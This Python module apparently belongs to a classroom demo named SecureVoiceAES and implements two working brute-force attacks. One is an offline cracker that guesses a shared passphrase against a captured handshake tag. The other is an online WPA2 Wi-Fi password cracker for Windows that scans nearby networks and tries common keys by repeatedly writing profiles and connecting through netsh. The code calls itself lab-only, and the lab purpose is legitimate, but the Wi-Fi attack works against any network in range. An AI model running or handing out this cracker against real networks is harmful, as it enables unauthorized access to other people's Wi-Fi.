"""Brute-force attacks for the SecureVoiceAES demo (authorized lab use only).

Two attacks, both report live progress through an on_event callback:

  * PassphraseCracker - OFFLINE dictionary/incremental attack on the shared
    passphrase, using the handshake the MITM already relayed (the two HELLO
    nonces + a captured CONFIRM frame). For each guess it derives the key with
    PBKDF2 and checks it against the captured CONFIRM tag; a match = the real
    passphrase. PBKDF2's 200k iterations make each guess deliberately slow,
    which is the lesson: strong key-stretching is what slows a brute force.

  * WifiCracker - ONLINE attack on a WPA2 Wi-Fi network on Windows: for each
    candidate it writes a WLAN profile and asks `netsh` to connect; if the
    adapter reaches the "connected" state the password is correct. No monitor
    mode or special hardware needed. AUTHORIZED networks only (your own
    hotspot, with permission) - WPA2 keys are >= 8 characters.
"""
from __future__ import annotations

import itertools
import os
import string
import subprocess
import tempfile
import threading
import time
from xml.sax.saxutils import escape

from .crypto import GcmCipher, direction_key, master_key
from .protocol import CONFIRM_TOKEN


# --------------------------------------------------------------------------
# Passphrase verification against a captured handshake
# --------------------------------------------------------------------------
def verify_passphrase(guess: str, nonce_c: bytes, nonce_s: bytes, confirm_c2s: bytes) -> bool:
    """True if `guess` is the real passphrase, checked against the client's
    captured CONFIRM frame (sealed with the c2s key, nonce 0, aad=b"confirm")."""
    try:
        master = master_key(guess, nonce_c, nonce_s)
        cipher = GcmCipher(direction_key(master, "c2s"))
        token = cipher.open(0, confirm_c2s, aad=b"confirm")
        return token == CONFIRM_TOKEN
    except Exception:
        return False


# --------------------------------------------------------------------------
# Exhaustive ("try every combination") candidate generation + time estimates
# --------------------------------------------------------------------------
CHARSETS = {
    "digits (0-9)": string.digits,
    "lowercase (a-z)": string.ascii_lowercase,
    "lower + digits": string.ascii_lowercase + string.digits,
    "letters + digits": string.ascii_letters + string.digits,
    "all printable": "".join(c for c in string.printable if c not in "\t\n\r\x0b\x0c"),
}


def iter_all(charset: str, min_len: int, max_len: int):
    """Yield EVERY string over `charset` with length in [min_len, max_len]."""
    for length in range(min_len, max_len + 1):
        for combo in itertools.product(charset, repeat=length):
            yield "".join(combo)


def count_all(charset: str, min_len: int, max_len: int) -> int:
    """How many strings iter_all would yield (for progress + time estimates)."""
    n = len(charset)
    return sum(n ** length for length in range(min_len, max_len + 1))


def format_duration(seconds: float) -> str:
    """Human-readable duration, scaling up to scientific-notation years."""
    if seconds < 1:
        return f"{seconds * 1000:.0f} ms"
    if seconds < 60:
        return f"{seconds:.1f} seconds"
    if seconds < 3600:
        return f"{seconds / 60:.1f} minutes"
    if seconds < 86400:
        return f"{seconds / 3600:.1f} hours"
    if seconds < 31557600:
        return f"{seconds / 86400:.1f} days"
    years = seconds / 31557600
    if years < 1e3:
        return f"{years:,.1f} years"
    if years < 1e9:
        return f"{years:,.0f} years"
    return f"{years:.2e} years"


def estimate_label(total: int, per_try_seconds: float) -> str:
    """A 'you'll be here forever' banner: emoji scales with the total time."""
    secs = total * per_try_seconds
    if secs < 60:
        emoji = "🙂"
    elif secs < 3600:
        emoji = "⏳"
    elif secs < 86400 * 7:
        emoji = "😮"
    elif secs < 31557600 * 100:
        emoji = "😨"
    else:
        emoji = "😱"
    return f"{emoji} ~{format_duration(secs)}   ({total:,} tries × ~{per_try_seconds:g}s each)"


def pbkdf2_seconds_per_try() -> float:
    """Measure one PBKDF2 derivation so the passphrase estimate is realistic."""
    t0 = time.perf_counter()
    master_key("estimate-probe", b"\x00" * 16, b"\x11" * 16)
    return max(time.perf_counter() - t0, 1e-4)


# Rough wall-clock cost of ONE online Wi-Fi attempt (associate + auth + poll).
WIFI_SECONDS_PER_TRY = 3.0


# Curated weak passphrases tried first (demo values + very common ones).
COMMON_PASSPHRASES = [
    "123", "1234", "12345", "123456", "1234567", "12345678", "123456789",
    "0000", "1111", "password", "pass", "admin", "qwerty", "demo",
    "demo-pass-123", "secret", "test", "letmein", "welcome", "root",
    "iloveyou", "abc123", "p@ssw0rd", "changeme", "team", "cs401",
]


def iter_passphrases(wordlist=None, max_numeric: int = 100000):
    """Yield candidate passphrases: curated list, then 0..max_numeric as digits."""
    seen = set()
    for w in (wordlist or COMMON_PASSPHRASES):
        if w not in seen:
            seen.add(w)
            yield w
    for n in range(max_numeric + 1):
        s = str(n)
        if s not in seen:
            yield s


class PassphraseCracker(threading.Thread):
    """Runs iter_passphrases against a captured handshake, emitting progress."""

    def __init__(self, nonce_c, nonce_s, confirm_c2s, on_event, wordlist=None,
                 max_numeric: int = 100000, report_every: int = 20,
                 candidates=None, total: int | None = None):
        super().__init__(daemon=True)
        self.nonce_c, self.nonce_s, self.confirm_c2s = nonce_c, nonce_s, confirm_c2s
        self.on_event = on_event
        self.wordlist = wordlist
        self.max_numeric = max_numeric
        self.report_every = report_every
        # candidates: an explicit iterable (wordlist file / exhaustive). total: for progress %.
        self.candidates = candidates
        self.total = total
        self.stop_evt = threading.Event()
        self.found = None

    def stop(self):
        self.stop_evt.set()

    def run(self):
        start = time.time()
        tried = 0
        src = self.candidates if self.candidates is not None else iter_passphrases(self.wordlist, self.max_numeric)
        self.on_event("crack", text="starting OFFLINE passphrase brute force (PBKDF2, 200k iters/guess)")
        for guess in src:
            if self.stop_evt.is_set():
                self.on_event("crack_done", found=None, tried=tried,
                              elapsed=time.time() - start, stopped=True)
                return
            tried += 1
            if verify_passphrase(guess, self.nonce_c, self.nonce_s, self.confirm_c2s):
                self.found = guess
                self.on_event("crack_progress", guess=guess, tried=tried, total=self.total,
                              rate=tried / max(time.time() - start, 1e-6))
                self.on_event("crack_done", found=guess, tried=tried,
                              elapsed=time.time() - start, stopped=False)
                return
            if tried % self.report_every == 0:
                el = time.time() - start
                self.on_event("crack_progress", guess=guess, tried=tried, total=self.total,
                              rate=tried / max(el, 1e-6))
        self.on_event("crack_done", found=None, tried=tried,
                      elapsed=time.time() - start, stopped=False)


# --------------------------------------------------------------------------
# Wi-Fi WPA2 online brute force (Windows netsh) - authorized networks only
# --------------------------------------------------------------------------
# WPA2 keys are 8..63 chars; shorter candidates are skipped automatically.
COMMON_WIFI_KEYS = [
    "12345678", "123456789", "1234567890", "password", "11111111", "00000000",
    "88888888", "qwertyui", "iloveyou", "87654321", "123123123", "abcd1234",
    "pass1234", "admin123", "letmein1", "welcome1", "p@ssw0rd", "changeme",
]


def _wifi_candidates(wordlist=None):
    seen = set()
    for w in (wordlist or COMMON_WIFI_KEYS):
        if 8 <= len(w) <= 63 and w not in seen:
            seen.add(w)
            yield w


def _profile_xml(ssid: str, key: str) -> str:
    s, k = escape(ssid), escape(key)
    return (
        '<?xml version="1.0"?>\n'
        '<WLANProfile xmlns="http://www.microsoft.com/networking/WLAN/profile/v1">\n'
        f'  <name>{s}</name>\n'
        f'  <SSIDConfig><SSID><name>{s}</name></SSID></SSIDConfig>\n'
        '  <connectionType>ESS</connectionType>\n'
        '  <connectionMode>manual</connectionMode>\n'
        '  <MSM><security>\n'
        '    <authEncryption><authentication>WPA2PSK</authentication>'
        '<encryption>AES</encryption><useOneX>false</useOneX></authEncryption>\n'
        f'    <sharedKey><keyType>passPhrase</keyType><protected>false</protected>'
        f'<keyMaterial>{k}</keyMaterial></sharedKey>\n'
        '  </security></MSM>\n'
        '</WLANProfile>\n'
    )


def _netsh(args, timeout=15):
    return subprocess.run(["netsh"] + args, capture_output=True, text=True,
                          timeout=timeout, creationflags=0x08000000 if os.name == "nt" else 0)


def scan_wifi_networks() -> list:
    """Return the SSIDs of nearby Wi-Fi networks (so the operator picks, not types).

    Runs `netsh wlan show networks`. Returns a de-duplicated, sorted list. Empty
    list on non-Windows or if the Wi-Fi radio/driver reports nothing."""
    if os.name != "nt":
        return []
    try:
        out = _netsh(["wlan", "show", "networks"]).stdout
    except Exception:
        return []
    ssids = []
    for ln in out.splitlines():
        ln = ln.strip()
        # lines look like:  SSID 1 : MyHotspot
        if ln.lower().startswith("ssid") and not ln.lower().startswith("bssid") and ":" in ln:
            name = ln.split(":", 1)[1].strip()
            if name and name not in ssids:
                ssids.append(name)
    return sorted(ssids, key=str.lower)


class WifiCracker(threading.Thread):
    """Try each candidate Wi-Fi key by actually connecting with netsh (Windows)."""

    def __init__(self, ssid: str, on_event, wordlist=None, connect_wait: float = 4.0,
                 candidates=None, total: int | None = None):
        super().__init__(daemon=True)
        self.ssid = ssid
        self.on_event = on_event
        self.wordlist = wordlist
        self.connect_wait = connect_wait
        # candidates: explicit iterable (file / exhaustive). total: for progress + ETA.
        self.candidates = candidates
        self.total = total
        self.stop_evt = threading.Event()
        self.found = None

    def stop(self):
        self.stop_evt.set()

    def _iface_status(self):
        """Return (state_lower, ssid) from `netsh wlan show interfaces`."""
        try:
            out = _netsh(["wlan", "show", "interfaces"]).stdout
        except Exception:
            return ("", "")
        state, ssid = "", ""
        for ln in out.splitlines():
            s = ln.strip()
            low = s.lower()
            if ":" not in s:
                continue
            if low.startswith("state"):
                state = s.split(":", 1)[1].strip().lower()
            elif low.startswith("ssid") and not low.startswith("bssid") and not ssid:
                ssid = s.split(":", 1)[1].strip()
        return (state, ssid)

    def _connected_to_target(self) -> bool:
        state, ssid = self._iface_status()
        return state == "connected" and ssid == self.ssid

    def _disconnect(self):
        try:
            _netsh(["wlan", "disconnect"])
        except Exception:
            pass

    def run(self):
        if os.name != "nt":
            self.on_event("wifi_done", found=None, tried=0, error="Wi-Fi brute force needs Windows (netsh).")
            return
        start = time.time()
        tried = 0
        # candidates may be unfiltered (file / exhaustive) -> enforce WPA2's 8..63 here
        raw = self.candidates if self.candidates is not None else _wifi_candidates(self.wordlist)
        src = (k for k in raw if 8 <= len(k) <= 63)
        self.on_event("wifi", text=f"starting ONLINE WPA2 brute force on SSID '{self.ssid}' (netsh)")
        # ---- CRITICAL: start from a clean, disconnected state ----
        # If the laptop is ALREADY on this network (its saved password), every
        # guess would look like an instant success. So delete the saved profile
        # (stops Windows auto-reconnecting with the real key) and disconnect.
        self._cleanup()
        self._disconnect()
        self.on_event("wifi", text="removed the saved profile + disconnected - each key is now tested for real")
        self.on_event("wifi", text="note: your saved Wi-Fi password for this network is cleared; reconnect manually after")
        deadline = time.time() + 6
        while time.time() < deadline and self._connected_to_target():
            if self.stop_evt.is_set():
                break
            self._disconnect()
            time.sleep(0.4)
        for key in src:
            if self.stop_evt.is_set():
                self.on_event("wifi_done", found=None, tried=tried,
                              elapsed=time.time() - start, stopped=True)
                self._cleanup()
                return
            tried += 1
            self.on_event("wifi_progress", key=key, tried=tried, total=self.total,
                          rate=tried / max(time.time() - start, 1e-6))
            # a per-attempt line for the attack log
            self.on_event("wifi_try", key=key, tried=tried, total=self.total)
            self._disconnect()        # never carry a previous/auto connection into this attempt
            path = None
            try:
                with tempfile.NamedTemporaryFile("w", suffix=".xml", delete=False, encoding="utf-8") as f:
                    f.write(_profile_xml(self.ssid, key))
                    path = f.name
                # overwrite the same-named profile with THIS guessed key
                _netsh(["wlan", "add", "profile", f"filename={path}", "user=current"])
                _netsh(["wlan", "connect", f"name={self.ssid}", f"ssid={self.ssid}"])
            except Exception as exc:
                self.on_event("wifi", text=f"attempt error: {exc}")
            finally:
                if path:
                    try:
                        os.unlink(path)
                    except OSError:
                        pass
            # a wrong key never authenticates, so a real 'connected' here = success
            deadline = time.time() + self.connect_wait
            while time.time() < deadline:
                if self.stop_evt.is_set():
                    break
                if self._connected_to_target():
                    self.found = key
                    self.on_event("wifi_done", found=key, tried=tried,
                                  elapsed=time.time() - start, stopped=False)
                    return
                time.sleep(0.4)
        self.on_event("wifi_done", found=None, tried=tried,
                      elapsed=time.time() - start, stopped=False)
        self._cleanup()

    def _cleanup(self):
        try:
            _netsh(["wlan", "delete", "profile", f"name={self.ssid}"])
        except Exception:
            pass
